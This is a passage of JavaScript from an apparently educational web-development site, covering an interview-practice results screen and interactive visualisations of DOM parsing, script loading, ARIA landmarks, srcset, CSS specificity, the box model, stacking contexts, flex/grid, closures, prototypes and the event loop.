    box.innerHTML=`<div id="iv-sum"></div><section class="gl iv-ans"><h3>Your answers</h3><p class="iv-sub">Open a question to see what you covered, what was missing and how you sounded.</p>${S.res.map((r,i)=>`<details class="iq iv-a" data-i="${i}"><summary><span><span class="iv-pc"></span><span>${r.x.q[0]}</span></span></summary><div class="iv-d"></div></details>`).join('')}</section>
    ${(S.skipped||[]).length?`<section class="gl iv-ans"><h3>Skipped</h3><ul class="iv-sk">${S.skipped.map(x=>`<li>${x.q[0]} <a href="${H(x.s.id)}">${esc(x.s.h)}</a></li>`).join('')}</ul></section>`:''}`;
    box.querySelectorAll('.iv-a').forEach(d=>{d.ontoggle=()=>{const b=d.querySelector('.iv-d');if(d.open&&!b.firstChild)b.innerHTML=detail(S.res[+d.dataset.i],+d.dataset.i);};});
    summary();focusH();
  }
  function summary(){
    const res=S.res,skip=S.skipped||[],score=Math.round(avg(res.map(pct))),vs=res.filter(r=>r.v&&r.v.words>=8).map(r=>r.v);
    IVP.hist[0].s=score;ivSave();const r0=IVP.hist[1]&&IVP.hist[1].l===lvl?IVP.hist[1].s:null;
    const tops=[...new Set(res.map(r=>r.x.m))].map(m=>[m,Math.round(avg(res.filter(r=>r.x.m===m).map(pct)))]).sort((a,b)=>a[1]-b[1]);
    const cnt={};vs.flatMap(v=>ivVoiceNotes(v)).forEach(([a,,k,t])=>{if(k==='part'){(cnt[a]=cnt[a]||{n:0,t}).n++;}});const work=Object.entries(cnt).filter(([,c])=>c.n>=Math.max(1,vs.length*.4)).sort((a,b)=>b[1].n-a[1].n).slice(0,3);
    const weak=res.filter(r=>!r.ok&&r.sc.score<60),wpm=vs.length?Math.round(avg(vs.map(v=>v.wpm))):0,fill=vs.reduce((t,v)=>t+v.fill.n,0);S.weak=weak.map(r=>r.x);
    // Each part of the voice as a line: the green part is the good range, the dot is you.
    const au=vs.filter(v=>v.audio),per=vs.length?avg(vs.map(v=>v.fill.n/(v.span/60||1))):0,line=(t,val,x,a,b,ok,n)=>`<div class="${ok?'good':'part'}"><dt>${t}<b>${val}</b></dt><dd><span class="iv-ln" aria-hidden="true" style="--x:${Math.round(Math.max(0,Math.min(100,x)))};--a:${a};--b:${b}"><i></i><u></u></span>${n}</dd></div>`;
    const lines=!vs.length?'':line('Pace',wpm,(wpm-50)/1.8,31,67,wpm>=105&&wpm<=175,'Words a minute. Between 110 and 170 is easy to follow.')+line('Filler words',fill,per*10,0,40,per<=4,per>4?'A silent pause sounds better than “um” or “like”.':'Not distracting.')
      +(au.length?(()=>{const p=avg(au.map(v=>Math.max(0,...v.pauses))),d=avg(au.map(v=>v.db));return line('Longest pause',p.toFixed(1)+' s',p*12.5,0,32,p<=2.6,p>2.6?'Say what you’re thinking about instead of going quiet.':'Short pauses between points are fine.')+line('Volume',d<-42?'Quiet':'Clear',(d+60)*2.5,45,100,d>=-42,d<-42?'Come closer to the microphone or speak up a little.':'Loud enough to follow.');})():'');
    $('#iv-sum').innerHTML=`<section class="gl iv-big"><p class="iv-sc"><b>${score}%</b><span>average match with our answers</span></p><h2>${score>=70?'Strong interview':score>=40?'A good base, with gaps':'More revision needed'}</h2><p class="lbl">${LEVELS[lvl]} interview. ${res.length} ${res.length===1?'question':'questions'} answered${skip.length?`, ${skip.length} skipped`:''}, ${Math.max(1,Math.round(S.used/60))} ${Math.round(S.used/60)>1?'minutes':'minute'}.${r0!=null?` Last time at this level: ${r0}%.`:''}</p><div class="hero-actions" id="iv-go"></div></section>
    <section class="gl iv-qs"><h3>Question by question</h3><div class="iv-qb" role="group" aria-label="Your questions">${res.map((r,i)=>`<button data-bar="${i}" style="--mc:${MC(r.x.m.id)};--p:${pct(r)/100}" aria-label="Question ${i+1}, ${esc(r.x.m.title)}: ${pct(r)}%. Open it."><span>${pct(r)}%</span><small>${i+1}</small></button>`).join('')}</div><p class="iv-sub">The score compares the ideas and terms in your answers with ours. It can be wrong about a correct answer in unusual words, and you can change that below.</p></section>
    ${vs.length?`<section class="gl iv-vp"><h3>Your voice</h3><dl class="iv-vs">${lines}</dl>${work.length?`<ul class="iv-work">${work.map(([a,c])=>`<li><b>${a}.</b> ${c.t}</li>`).join('')}</ul>`:''}</section>`:''}
    <section class="gl iv-bt"><h3>By topic</h3><ul class="iv-tp">${tops.map(([m,s])=>`<li style="--mc:${MC(m.id)}"><span>${esc(m.title)}</span><b>${s}%</b><i style="--p:${s}"></i></li>`).join('')}</ul></section>`;
    $('#iv-sum').className=vs.length?'':'nov';
    box.querySelectorAll('.iv-a').forEach(d=>{const s=pct(res[+d.dataset.i]),p=d.querySelector('.iv-pc');p.textContent=s+'%';p.className='iv-pc '+ivVerdict(s)[0];});
    $('#iv-go').innerHTML=`${weak.length?`<button class="cta" data-retry>Try the ${weak.length===1?'missed one':weak.length+' missed ones'} again</button>`:''}<button class="cta${weak.length?' ghost':''}" data-new>New interview</button>`;
  }
  const redo=i=>{const r=S.res[i];mark(r);const d=box.querySelector(`.iv-a[data-i="${i}"] .iv-d`);d.innerHTML=detail(r,i);summary();};
  box.onclick=e=>{const b=e.target.closest('button');if(!b||b.disabled)return;const d=b.dataset,h=k=>k in d;
    if(d.lvl){const was=lvl;lvl=d.lvl;setup(`[data-lvl="${d.lvl}"]`);}
    else if(d.min){mins=+d.min;setup(`[data-min="${d.min}"]`);}
    else if(d.m){mods.has(d.m)?mods.delete(d.m):mods.add(d.m);setup(`[data-m="${d.m}"]`);}
    else if(h('all')){mods=mods.size===M.length?new Set():new Set(M.map(m=>m.id));setup('[data-all]');}
    else if(h('voice')){voice=d.voice==='1';setup(`[data-voice="${d.voice}"]`);}
    else if(h('bar')){const t=box.querySelector(`.iv-a[data-i="${d.bar}"]`);t.open=true;t.scrollIntoView({block:'center',behavior:RM()?'auto':'smooth'});t.querySelector('summary').focus({preventScroll:true});}
    else if(d.sub){sub=d.sub;setup(`[data-sub="${d.sub}"]`);}else if(h('test'))micTest();
    else if(h('start'))start();else if(h('retry')){const w=S.weak;start(w);}else if(h('new'))setup('[data-lvl]');
    else if(!S)return;
    else if(h('answer')){S.phase='x';IV_IO.hush();S.voice?listen():type();}else if(h('listen'))listen();else if(h('type'))type();else if(h('submit'))submit();
    else if(h('again')){const s=S,p=S.phase;if(p==='listen'||p==='wait'){S.rec&&S.rec.stop();S.rec=null;if(S.meter)S.meter.stop();}if(p==='type'){IV_IO.say(ivSpeech(S.list[S.i].q[0]),S.lang);return;}stage('ask');S.text='';const i=S.i;IV_IO.say(ivSpeech(S.list[i].q[0]),S.lang).then(()=>{if(S===s&&S.i===i&&S.phase==='ask')answer();});}
    else if(h('skip')){if(S.rec){S.rec.stop();S.rec=null;}if(S.meter)S.meter.stop();IV_IO.hush();(S.skipped=S.skipped||[]).push(S.list[S.i]);QM[S.list[S.i].k]='again';saveQM();next();}
    else if(h('end'))report();
    else if(h('ok')){S.res[+d.ok].ok=true;redo(+d.ok);}
    else if(h('recheck')){const i=+d.recheck,r=S.res[i],t=$('#iv-fix'+i).value.trim();if(!t)return;r.t=t;r.ok=false;r.sc=ivScore(r.x.q[0],r.x.q[1],t,S.freq,r.x.s);redo(i);box.querySelector(`.iv-a[data-i="${i}"]`).scrollIntoView({block:'start'});}
  };
  box.onchange=e=>{if(e.target.id==='mk-missed'){missed=e.target.checked;setup('#mk-missed');}else if(e.target.id==='iv-lang'){lang=e.target.value;IVP.lang=lang;ivSave();}};
  setup();
}
VIZ.dom=el=>{
  const b=hd(el,'Watch the parser build, and repair, a tree','Switch between valid markup and invalid nesting. Dashed nodes are text; pink nodes were created by error recovery.');
  const flow=`<div class="flow" style="margin-bottom:16px"><div class="chip">Bytes<small>3C 70 3E</small></div><span class="arw">→</span><div class="chip">Characters<small>&lt;p&gt;</small></div><span class="arw">→</span><div class="chip">Tokens<small>StartTag p</small></div><span class="arw">→</span><div class="chip">Nodes<small>HTMLParagraphElement</small></div><span class="arw">→</span><div class="chip hot">DOM tree<small>live, queryable</small></div></div>`;
  const ex={
    valid:{src:'<body>\n  <h1>Hello</h1>\n  <p>Hi there</p>\n</body>',t:['html',[['head',[]],['body',[['h1',[['"Hello"',[],'txt']]],['p',[['"Hi there"',[],'txt']]]]]]],n:'Valid markup maps one-to-one onto the tree. The parser still adds html and head for you, even though the source never wrote them.'},
    bad:{src:'<body>\n  <p><div>Hi</div></p>\n</body>',t:['html',[['head',[]],['body',[['p',[],'warn'],['div',[['"Hi"',[],'txt']]],['p',[],'warn']]]]],n:'A div can’t live inside a p, so the parser closes the first p early and turns the stray </p> into a new empty paragraph. A React tree that expected p > div now mismatches on hydration.'},
    table:{src:'<table>\n  <tr><td>A</td></tr>\n</table>',t:['html',[['head',[]],['body',[['table',[['tbody',[['tr',[['td',[['"A"',[],'txt']]]]]],'warn']]]]]]],n:'Rows written straight inside a table get an implied tbody. If JSX writes table > tr without tbody, React warns because the browser inserted a node React doesn’t know about.'}
  };
  const tree=n=>`<li><span class="node ${n[2]||'el'}">${esc(n[2]==='txt'?n[0]:'<'+n[0]+'>')}</span>${n[1].length?'<ul>'+n[1].map(tree).join('')+'</ul>':''}</li>`;
  b.innerHTML=flow;
  const box=document.createElement('div');
  const draw=k=>{const e=ex[k];box.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:16px"><div><p class="lbl" style="margin:0 0 6px">Source</p><pre style="margin:0"><code>${esc(e.src)}</code></pre></div><div><p class="lbl" style="margin:0 0 6px">Resulting DOM</p><ul class="tree">${tree(e.t)}</ul></div></div><div class="step-note">${esc(e.n)}</div>`;};
  segs(b,'Markup',[['valid','Valid'],['bad','p containing div'],['table','table without tbody']],'valid',draw);
  b.appendChild(box);draw('valid');
};

VIZ.scripts=el=>{
  const b=hd(el,'How each script type interacts with parsing','Pick a loading mode. Purple is HTML parsing, teal is downloading, pink is executing. The dashed line is DOMContentLoaded.');
  const C={p:'var(--c1)',f:'var(--c2)',e:'var(--c3)'};
  const D={
    classic:{p:[[0,30],[65,100]],f:[[30,55]],e:[[55,65]],d:100,n:'The parser stops at the tag, waits for the download and execution, then resumes. The gap in the purple bar is time the page can’t render.'},
    async:{p:[[0,50],[60,100]],f:[[15,50]],e:[[50,60]],d:100,n:'The download runs alongside parsing. The script executes the moment it arrives, pausing the parser only while it runs. Order between async scripts isn’t guaranteed: fine for analytics, wrong for dependent code.'},
    defer:{p:[[0,80]],f:[[15,45]],e:[[80,90]],d:92,n:'Downloads in parallel, executes after parsing, in document order, before DOMContentLoaded. The best default for app scripts in head.'},
    module:{p:[[0,80]],f:[[15,32],[34,50]],e:[[80,90]],d:92,n:'Deferred by default. It also fetches its import graph (the second download), runs in strict mode, and only ever executes once. Add async to run it as soon as it’s ready.'}
  };
  const lanes=document.createElement('div');
  lanes.innerHTML=['Parse','Download','Execute'].map((l,i)=>`<div class="lane"><span>${l}</span><div class="track" data-k="${'pfe'[i]}"></div></div>`).join('');
  const note=el.ownerDocument.createElement('div');note.className='step-note';
  const draw=m=>{const d=D[m];lanes.querySelectorAll('.track').forEach(t=>{const k=t.dataset.k;t.innerHTML=d[k].map(([a,z])=>`<div class="seg" style="left:${a}%;width:${z-a}%;background:${C[k]}"></div>`).join('')+`<div class="mark" style="left:calc(${d.d}% - 2px)"></div>`;});note.textContent=d.n;};
  segs(b,'',[['classic','<script>'],['async','async'],['defer','defer'],['module','type="module"']],'classic',draw);
  b.appendChild(lanes);b.appendChild(note);draw('classic');
};

VIZ.landmarks=el=>{
  const b=hd(el,'Tap a region to hear what a screen reader gets','Each semantic element maps to an implicit ARIA role that users can jump between.');
  const R={header:['banner','"banner landmark". Only when it’s not inside article, aside, main, nav or section.'],nav:['navigation','"navigation landmark". With two navs, name them: aria-label="Primary" and "Footer".'],main:['main','"main landmark". Use exactly one visible main, and point the skip link at it.'],article:['article','A self-contained piece that could be syndicated: a post, a comment, a card in a feed.'],aside:['complementary','"complementary landmark". Related content such as related links or ads.'],footer:['contentinfo','"content info landmark". Only at page level, not inside an article.'],div:['generic','Nothing. A div announces nothing and can’t be jumped to. That’s what "div soup" means for assistive tech.']};
  const w=document.createElement('div');w.className='wire';
  w.innerHTML=`<button data-k="header" style="grid-column:1/4">&lt;header&gt;</button><button data-k="nav">&lt;nav&gt;</button><button data-k="main" style="display:grid;gap:8px;align-content:start">&lt;main&gt;<span data-k="article" style="border:1px dashed var(--c1);border-radius:8px;padding:14px;display:block">&lt;article&gt;</span></button><button data-k="aside">&lt;aside&gt;</button><button data-k="footer" style="grid-column:1/3">&lt;footer&gt;</button><button data-k="div">&lt;div&gt;</button>`;
  const out=document.createElement('div');out.className='out';
  const show=k=>{out.innerHTML=`<b class="mono">role="${R[k][0]}"</b><br>${esc(R[k][1])}`;w.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x.dataset.k===k||(k==='article'&&x.dataset.k==='main')));};
  w.onclick=e=>{const t=e.target.closest('[data-k]');if(t){e.stopPropagation();show(t.dataset.k);}};
  b.appendChild(w);b.appendChild(out);show('main');
};

VIZ.srcset=el=>{
  const b=hd(el,'Which image will the browser download?','Drag the viewport width and change the pixel density. sizes="(max-width: 768px) 100vw, 50vw"');
  const W=[400,800,1200,1600,2400];let dpr=2,vw=1280;
  b.innerHTML=`<div class="ctrls" style="flex-wrap:nowrap"><span class="lbl" style="width:90px">Viewport</span><input type="range" id="ss-vw" min="320" max="1920" step="10" value="1280" aria-label="Viewport width"><b id="ss-vwo" style="min-width:64px;text-align:right">1280px</b></div>`;
  segs(b,'Device pixel ratio',[['1','1x'],['2','2x'],['3','3x']],'2',v=>{dpr=+v;calc();});
  const m=document.createElement('div');m.className='metric';b.appendChild(m);
  const list=document.createElement('div');b.appendChild(list);
  const why=document.createElement('div');why.className='step-note mono';why.style.fontSize='13.5px';b.appendChild(why);
  const calc=()=>{const mob=vw<=768,slot=Math.round(mob?vw:vw*.5),need=Math.round(slot*dpr),pick=W.find(w=>w>=need)||W[W.length-1];
    b.querySelector('#ss-vwo').textContent=vw+'px';
    m.innerHTML=`<div><span>Slot from sizes</span><b>${slot}px</b></div><div><span>Pixels needed</span><b>${need}</b></div><div><span>Downloads</span><b style="color:var(--acc)">${pick}w</b></div><div><span>Wasted vs 2400w</span><b>${Math.round((1-(pick*pick)/(2400*2400))*100)}%</b></div>`;
    list.innerHTML=W.map(w=>`<div class="lane"><span class="mono" style="font-size:12.5px">hero-${w}.jpg</span><div class="track" style="background:none"><div class="seg" style="left:0;width:${w/24}%;background:${w===pick?'var(--c2)':'var(--soft)'}"></div></div></div>`).join('');
    why.textContent=(mob?'(max-width:768px) matched → 100vw':'no match → 50vw')+' → '+slot+'px × '+dpr+' = '+need+'px → smallest candidate ≥ '+need+' is '+pick+'w';};
  b.querySelector('#ss-vw').oninput=e=>{vw=+e.target.value;calc();};calc();
};

function spec(s){
  let a=0,bb=0,c=0;s=' '+s.trim()+' ';
  s=s.replace(/:(where|is|not|has)\(([^()]*)\)/g,(x,f,args)=>{if(f!=='where'){const best=args.split(',').map(spec).sort((p,q)=>q[0]-p[0]||q[1]-p[1]||q[2]-p[2])[0];a+=best[0];bb+=best[1];c+=best[2];}return ' ';});
  s=s.replace(/\[[^\]]*\]/g,()=>{bb++;return ' '});
  s=s.replace(/#[\w-]+/g,()=>{a++;return ' '});
  s=s.replace(/\.[\w-]+/g,()=>{bb++;return ' '});
  s=s.replace(/::[\w-]+(\([^)]*\))?/g,()=>{c++;return ' '});
  s=s.replace(/:(before|after|first-line|first-letter)\b/g,()=>{c++;return ' '});
  s=s.replace(/:[\w-]+(\([^)]*\))?/g,()=>{bb++;return ' '});
  (s.match(/[a-zA-Z][\w-]*/g)||[]).forEach(()=>c++);
  return [a,bb,c];
}
VIZ.specificity=el=>{
  const b=hd(el,'Specificity calculator: which selector wins?','Type any two selectors, or pick a preset. Columns are compared left to right; the first difference decides.');
  const P=[['#nav a','.menu .item a.link'],['.btn.primary','button:hover'],[':where(#app) .card','.card'],['ul li:nth-child(2)','li.active'],[':is(#a, .b) p','#x p'],['a::before','a:hover']];
  b.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px"><label><span class="lbl">Selector A</span><input type="text" id="sp-a" value="${esc(P[0][0])}"></label><label><span class="lbl">Selector B</span><input type="text" id="sp-b" value="${esc(P[0][1])}"></label></div><div class="ctrls" style="margin-top:12px"><span class="lbl">Presets</span>${P.map((p,i)=>`<button class="btn" data-i="${i}">${i+1}</button>`).join('')}</div><div id="sp-out"></div>`;
  const out=b.querySelector('#sp-out');
  const card=(lbl,s,v,win)=>`<div style="border:2px solid ${win?'var(--acc)':'var(--line)'};border-radius:12px;padding:12px"><p class="lbl" style="margin:0">${lbl} ${win?'<span class="badge acc">wins</span>':''}</p><p class="mono" style="margin:4px 0 10px;overflow-wrap:anywhere">${esc(s)}</p><div style="display:grid;grid-template-columns:repeat(3,1fr);gap:6px;text-align:center">${['IDs','Classes, attrs, :pseudo','Elements, ::pseudo'].map((t,i)=>`<div style="background:var(--soft);border-radius:8px;padding:8px 4px"><b style="font:800 28px Inter;color:${['var(--c3)','var(--c1)','var(--c2)'][i]}">${v[i]}</b><span style="display:block;font-size:12px;color:var(--mute)">${t}</span></div>`).join('')}</div></div>`;
  const calc=()=>{const A=b.querySelector('#sp-a').value,B=b.querySelector('#sp-b').value,x=spec(A),y=spec(B);let w=0;for(let i=0;i<3;i++){if(x[i]!==y[i]){w=x[i]>y[i]?1:2;break;}}
    out.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px;margin-top:6px">${card('A',A,x,w===1)}${card('B',B,y,w===2)}</div><div class="step-note">${w===0?'Tie: equal specificity, so the rule that appears later in the stylesheet wins (if both are in the same layer).':`${w===1?'A':'B'} wins at the ${['ID','class','element'][[0,1,2].find(i=>x[i]!==y[i])]} column, before the later columns are even looked at.`}</div>`;};
  b.oninput=calc;b.onclick=e=>{const t=e.target.closest('[data-i]');if(!t)return;const p=P[+t.dataset.i];b.querySelector('#sp-a').value=p[0];b.querySelector('#sp-b').value=p[1];calc();};calc();
};

VIZ.boxmodel=el=>{
  const b=hd(el,'Box model: what does width actually mean?','Move the sliders and switch box-sizing. Drawn at real pixel size.');
  let bs='content-box';const v={w:160,p:20,bd:6,m:16};
  segs(b,'box-sizing',['content-box','border-box'],bs,x=>{bs=x;draw();});
  const sl=document.createElement('div');sl.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:4px 18px';
  sl.innerHTML=[['w','width',60,260],['p','padding',0,40],['bd','border',0,20],['m','margin',0,40]].map(([k,l,mn,mx])=>`<label class="lbl">${l}: <b id="bm-${k}o">${v[k]}px</b><input type="range" min="${mn}" max="${mx}" value="${v[k]}" data-k="${k}"></label>`).join('');
  b.appendChild(sl);
  const stage=document.createElement('div');stage.style.cssText='overflow-x:auto;padding:12px 0';b.appendChild(stage);
  const out=document.createElement('div');out.className='metric';b.appendChild(out);
  const draw=()=>{const cw=bs==='content-box'?v.w:Math.max(0,v.w-2*v.p-2*v.bd),total=cw+2*v.p+2*v.bd;
    for(const k in v)b.querySelector('#bm-'+k+'o').textContent=v[k]+'px';
    stage.innerHTML=`<div style="display:inline-block;padding:${v.m}px;background:color-mix(in srgb,var(--c4) 22%,transparent);outline:1px dashed var(--c4)"><div style="width:${total}px;padding:${v.p}px;border:${v.bd}px solid var(--c1);background:color-mix(in srgb,var(--c2) 22%,transparent);box-sizing:border-box"><div style="height:60px;background:var(--panel);border:1px solid var(--line);display:grid;place-items:center;font:13px 'JetBrains Mono'">${cw}px</div></div></div>`;
    out.innerHTML=`<div><span>Content width</span><b>${cw}px</b></div><div><span>Border box (visible)</span><b>${total}px</b></div><div><span>Space taken incl. margin</span><b>${total+2*v.m}px</b></div>`;};
  sl.oninput=e=>{const k=e.target.dataset.k;if(k){v[k]=+e.target.value;draw();}};
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--c4)"></i>Margin</span><span><i style="border-color:var(--c1)"></i>Border</span><span><i style="border-color:var(--c2)"></i>Padding</span><span><i style="border-color:var(--line)"></i>Content</span>';b.appendChild(lg);
  draw();
};

VIZ.stacking=el=>{
  const b=hd(el,'Why z-index: 9999 still loses','The pink modal has z-index 9999. The blue header has z-index 10. Change what the modal’s wrapper does.');
  const N={auto:'The wrapper has z-index auto and creates no stacking context, so the modal competes directly in the root context: 9999 beats 10.',z1:'position: relative plus z-index: 1 makes the wrapper a stacking context ranked at 1. Everything inside, including the 9999 modal, is painted as part of that 1-level unit, so it sits below the header at 10.',tf:'transform creates a stacking context too, even with z-index auto. The wrapper is painted at the z-index 0 level, so the modal can never rise above the header.',op:'opacity below 1 also creates a stacking context. This one catches people out: a fade-in animation on a wrapper suddenly breaks a dropdown.',portal:'Portalled: the modal is rendered as a direct child of the root container (React createPortal into body), so 9999 competes at the top level again. The native top layer (dialog, popover) avoids the problem entirely.'};
  const st=document.createElement('div');st.style.cssText='position:relative;height:230px;isolation:isolate;margin-top:4px;border-radius:12px;overflow:hidden;border:1px solid var(--line)';
  const note=document.createElement('div');note.className='step-note';
  const draw=m=>{const wcss=m==='z1'?'z-index:1;':m==='tf'?'transform:translateZ(0);':m==='op'?'opacity:.97;':'';
    const modal=`<div style="position:absolute;${m==='portal'?'top:44px;left:34%;':'top:4px;left:30%;'}width:40%;height:120px;z-index:9999;background:var(--c3);color:#fff;border-radius:10px;padding:10px;font:600 13px 'JetBrains Mono'">modal<br>z-index: 9999</div>`;
    st.innerHTML=`<div style="position:absolute;top:0;left:0;right:0;height:78px;z-index:10;background:var(--c1);color:#fff;padding:10px 14px;font:600 13px 'JetBrains Mono'">header · z-index: 10</div><div style="position:absolute;top:40px;left:16px;right:16px;bottom:12px;background:var(--soft);border:2px dashed var(--mute);border-radius:10px;${wcss}"><div style="position:absolute;bottom:8px;left:12px;font:13px 'JetBrains Mono';color:var(--mute)">wrapper ${esc(wcss||'z-index: auto')}</div>${m==='portal'?'':modal}</div>${m==='portal'?modal:''}`;
    note.textContent=N[m];};
  segs(b,'Wrapper',[['auto','z-index: auto'],['z1','z-index: 1'],['tf','transform'],['op','opacity: .97'],['portal','Portal to body']],'auto',draw);
  b.appendChild(st);b.appendChild(note);draw('auto');
};

VIZ.flexgrid=el=>{
  const b=hd(el,'Flexbox and Grid playground','Live CSS on real elements. The code below updates as you change settings.');
  let mode='flex';const f={dir:'row',jc:'flex-start',ai:'stretch',wrap:'nowrap'};const g={cols:'repeat(3, 1fr)',gap:10};
  const ctr=document.createElement('div');const stage=document.createElement('div');const code=document.createElement('pre');
  const build=()=>{ctr.innerHTML='';
    if(mode==='flex'){segs(ctr,'flex-direction',['row','column'],f.dir,v=>{f.dir=v;draw()});segs(ctr,'justify-content',['flex-start','center','space-between','space-evenly'],f.jc,v=>{f.jc=v;draw()});segs(ctr,'align-items',['stretch','flex-start','center','flex-end'],f.ai,v=>{f.ai=v;draw()});segs(ctr,'flex-wrap',['nowrap','wrap'],f.wrap,v=>{f.wrap=v;draw()});}
    else{segs(ctr,'grid-template-columns',[['repeat(3, 1fr)','repeat(3, 1fr)'],['200px 1fr','200px 1fr'],['1fr 2fr 1fr','1fr 2fr 1fr'],['repeat(auto-fit, minmax(120px, 1fr))','auto-fit minmax']],g.cols,v=>{g.cols=v;draw()});const d=document.createElement('label');d.className='lbl';d.innerHTML=`gap: <b id="fg-g">${g.gap}px</b><input type="range" min="0" max="30" value="${g.gap}">`;d.querySelector('input').oninput=e=>{g.gap=+e.target.value;draw()};ctr.appendChild(d);}
    draw();};
  const sizes=[[60,40],[110,64],[80,30],[140,50],[70,80]];
  const draw=()=>{let css;
    if(mode==='flex'){css=`display: flex;\nflex-direction: ${f.dir};\njustify-content: ${f.jc};\nalign-items: ${f.ai};\nflex-wrap: ${f.wrap};\ngap: 8px;`;
      stage.style.cssText=`display:flex;flex-direction:${f.dir};justify-content:${f.jc};align-items:${f.ai};flex-wrap:${f.wrap};gap:8px;overflow:auto;min-height:${f.dir==='column'?360:170}px;background:var(--soft);border-radius:10px;padding:10px;border:1px dashed var(--line)`;
      stage.innerHTML=sizes.map((s,i)=>`<div style="${f.ai==='stretch'?'':'height:'+s[1]+'px;'}width:${f.dir==='column'&&f.ai==='stretch'?'auto':s[0]+'px'};${f.dir==='column'?'min-height:30px;':''}background:var(--c${i%4+1});color:#fff;border-radius:8px;font:600 13px 'JetBrains Mono';display:grid;place-items:center;flex:none">${i+1}</div>`).join('');}
    else{css=`display: grid;\ngrid-template-columns: ${g.cols};\ngap: ${g.gap}px;`;const gg=b.querySelector('#fg-g');if(gg)gg.textContent=g.gap+'px';
      stage.style.cssText=`display:grid;grid-template-columns:${g.cols};gap:${g.gap}px;background:var(--soft);border-radius:10px;padding:10px;border:1px dashed var(--line)`;
      stage.innerHTML=Array.from({length:7},(x,i)=>`<div style="min-width:0;height:56px;background:var(--c${i%4+1});color:#fff;border-radius:8px;font:600 13px 'JetBrains Mono';display:grid;place-items:center">${i+1}</div>`).join('');}
    code.innerHTML='<code>.container {\n  '+esc(css).replace(/\n/g,'\n  ')+'\n}</code>';};
  segs(b,'Layout',[['flex','Flexbox'],['grid','Grid']],'flex',v=>{mode=v;build()});
  b.appendChild(ctr);b.appendChild(stage);b.appendChild(code);build();
};

VIZ.scope=el=>{
  const b=hd(el,'Closures: environments that outlive their call','Call next() and watch the count live on inside counter’s environment, after counter() has returned. Make a second counter to get a separate environment.');
  let envs=[{n:'next',c:0}];
  const stage=document.createElement('div');const log=document.createElement('div');log.className='out mono';log.style.fontSize='13.5px';
  const ctl=document.createElement('div');ctl.className='ctrls';
  const draw=()=>{ctl.innerHTML=envs.map((e,i)=>`<button class="btn pri" data-i="${i}">${e.n}()</button>`).join('')+(envs.length<3?'<button class="btn" data-a="new">const other = counter()</button>':'')+'<button class="btn" data-a="reset">Reset</button>';
    stage.innerHTML=`<div style="border:2px solid var(--line);border-radius:14px;padding:12px"><p class="lbl" style="margin:0 0 8px">Global environment · <span class="mono">counter: function, ${envs.map(e=>e.n).join(', ')}: closures</span></p><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:10px">${envs.map(e=>`<div style="border:2px solid var(--c1);border-radius:12px;padding:10px;background:color-mix(in srgb,var(--c1) 8%,var(--panel))"><p class="lbl" style="margin:0">counter() environment, kept alive by <b class="mono">${e.n}</b></p><p class="mono" style="margin:6px 0 10px;font-size:15px">count = <b id="cnt-${e.n}" style="color:var(--acc);font-size:22px">${e.c}</b></p><div style="border:2px dashed var(--c2);border-radius:10px;padding:8px"><p class="lbl" style="margin:0">arrow function: <span class="mono">() =&gt; ++count</span></p><p style="margin:2px 0 0;font-size:13px;color:var(--mute)">[[Environment]] → outer counter() scope</p></div></div>`).join('')}</div></div>`;};
  ctl.onclick=e=>{const t=e.target.closest('button');if(!t)return;
    if(t.dataset.i!=null){const en=envs[+t.dataset.i];en.c++;log.textContent=`${en.n}() → looks up count: not in its own scope, found one level out → returns ${en.c}`;}
    else if(t.dataset.a==='new'){envs.push({n:envs.length===1?'other':'third',c:0});log.textContent='A new call to counter() creates a brand-new environment with its own count = 0.';}
    else{envs=[{n:'next',c:0}];log.textContent='Reset.';}
    draw();const c=stage.querySelector('#cnt-'+(t.dataset.i!=null?envs[+t.dataset.i].n:'x'));if(c)c.parentElement.classList.add('flash');};
  log.textContent='const next = counter();  // counter has returned, but its scope lives on';
  b.appendChild(ctl);b.appendChild(stage);b.appendChild(log);draw();
};

VIZ.proto=el=>{
  const b=hd(el,'Property lookup walks the prototype chain','class Dog extends Animal. Pick a property and watch the engine search for it.');
  const chain=[['rex (instance)',['name']],['Dog.prototype',['bark','constructor']],['Animal.prototype',['eat']],['Object.prototype',['toString','hasOwnProperty']],['null',[]]];
  const row=document.createElement('div');row.className='flow';const out=document.createElement('div');out.className='step-note';
  let timer;
  const draw=(hot,found)=>{row.innerHTML=chain.map((c,i)=>`<div class="chip${i===hot?(found?' ok':' hot'):''}${hot!=null&&i<hot?' off':''}"><b class="mono" style="font-size:13px">${c[0]}</b><small class="mono">${c[1].join(', ')||'end of chain'}</small></div>${i<chain.length-1?'<span class="arw">→</span>':''}`).join('');};
  const look=p=>{clearInterval(timer);let i=0;draw(0,chain[0][1].includes(p));out.textContent='Looking for rex.'+p+'…';
    timer=setInterval(()=>{if(chain[i][1].includes(p)){clearInterval(timer);out.textContent=`Found "${p}" on ${chain[i][0]} after ${i} hop${i===1?'':'s'}.${i?' The instance doesn’t own it; it’s inherited.':' It’s an own property.'}`;return;}
      i++;if(i===chain.length-1){clearInterval(timer);draw(i,false);out.textContent=`Reached null: rex.${p} is undefined. Calling it would throw "rex.${p} is not a function".`;return;}draw(i,chain[i][1].includes(p));},650);};
  segs(b,'Look up',[['name','name'],['bark','bark'],['eat','eat'],['toString','toString'],['fly','fly']],'',look);
  b.appendChild(row);b.appendChild(out);draw(null);out.textContent='rex.__proto__ === Dog.prototype; Dog.prototype.__proto__ === Animal.prototype';
};

VIZ.eventloop=el=>{
  const b=hd(el,'Step through the event loop','Predict the console output, then step through. Highlighted code is what’s running.');
  const code=["console.log('A');","setTimeout(() => console.log('B'), 0);","Promise.resolve().then(() => console.log('C'));","queueMicrotask(() => console.log('D'));","console.log('E');"];
  const S=[
    {l:-1,s:['script'],w:[],mi:[],ma:[],o:'',n:'The whole script is the first task. It goes onto the call stack.'},
    {l:0,s:['script','console.log(A)'],w:[],mi:[],ma:[],o:'A',n:'Synchronous: logs A immediately.'},
    {l:1,s:['script','setTimeout'],w:['timer 0ms → B'],mi:[],ma:[],o:'A',n:'setTimeout hands the callback to the browser’s timer. JS moves on at once.'},
